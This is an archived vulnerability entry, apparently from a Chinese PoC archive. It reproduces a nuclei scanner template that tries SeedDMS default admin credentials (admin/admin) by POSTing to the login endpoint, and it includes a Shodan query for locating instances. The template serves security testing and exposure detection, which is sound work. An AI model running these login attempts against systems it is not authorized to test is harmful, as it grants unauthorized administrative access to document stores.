---
title: 'seeddms-default-login: SeedDMS Default Login'
cve: ''
severity: 高危
type: ''
vendor: seeddms
product: seeddms default login
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/seeddms/seeddms-default-login.yaml
biupoc_url: https://poc.biu.life/ti/dYgHuFg_rhSw2dWJ8Sr55aT0ohBPL7kg5KFzzB7QaKRfqvKwPllPdoXfltF_hobUh5mwmaJW_GSovUe_
references:
- https://s4e.io/tools/seeddms-default-login-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/seeddms/seeddms-default-login.yaml
- https://accesschecker.net/en/brand/seeddms
- https://www.redhat.com/en/blog/install-seeddms
- https://www.seeddms.org/about/
- https://sourceforge.net/p/seeddms/discussion/general/thread/199d26ce/
- https://thejsdeveloper.wordpress.com/2019/07/31/installation-of-seed-dms/
- https://seeddms.dalescott.net/manual/settings.html
- https://www.seeddms.org/
- https://sourceforge.net/p/seeddms/discussion/general/thread/fa81369b/
---

# seeddms-default-login: SeedDMS Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/dYgHuFg_rhSw2dWJ8Sr55aT0ohBPL7kg5KFzzB7QaKRfqvKwPllPdoXfltF_hobUh5mwmaJW_GSovUe_) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：seeddms default login
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

SeedDMS default admin credentials were discovered.

## PoC

```yaml
id: seeddms-default-login

info:
  name: SeedDMS Default Login
  author: alifathi-h1
  severity: high
  description: SeedDMS default admin credentials were discovered.
  reference:
    - https://www.seeddms.org/index.php?id=2
    - https://www.redhat.com/sysadmin/install-seeddms
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:seeddms:seeddms:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    shodan-query: http.title:"SeedDMS"
    product: seeddms
    vendor: seeddms
  tags: default-login,seeddms,vuln

http:
  - raw:
      - |
        POST /op/op.Login.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8

        login={{username}}&pwd={{password}}&lang=

    payloads:
      username:
        - admin
      password:
        - admin
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: word
        part: header
        words:
          - 'Location: /out/out.ViewFolder.php'

      - type: status
        status:
          - 302
# digest: 4b0a004830460221008e78a4b99cfd0aaf91de7ef7c9734fbad0fe411640b3a7649fcf993ebd0e68fa022100ca7b6267f773dfa1554b8370c0a97e1291f61947f4a6db91c85835a29f64cdf9:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_seeddms-default-login-seeddms-default-login.yaml`](../../pocs/2025/2025_seeddms-default-login-seeddms-default-login.yaml)


## 参考链接

- https://s4e.io/tools/seeddms-default-login-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/seeddms/seeddms-default-login.yaml
- https://accesschecker.net/en/brand/seeddms
- https://www.redhat.com/en/blog/install-seeddms
- https://www.seeddms.org/about/
- https://sourceforge.net/p/seeddms/discussion/general/thread/199d26ce/
- https://thejsdeveloper.wordpress.com/2019/07/31/installation-of-seed-dms/
- https://seeddms.dalescott.net/manual/settings.html
- https://www.seeddms.org/
- https://sourceforge.net/p/seeddms/discussion/general/thread/fa81369b/
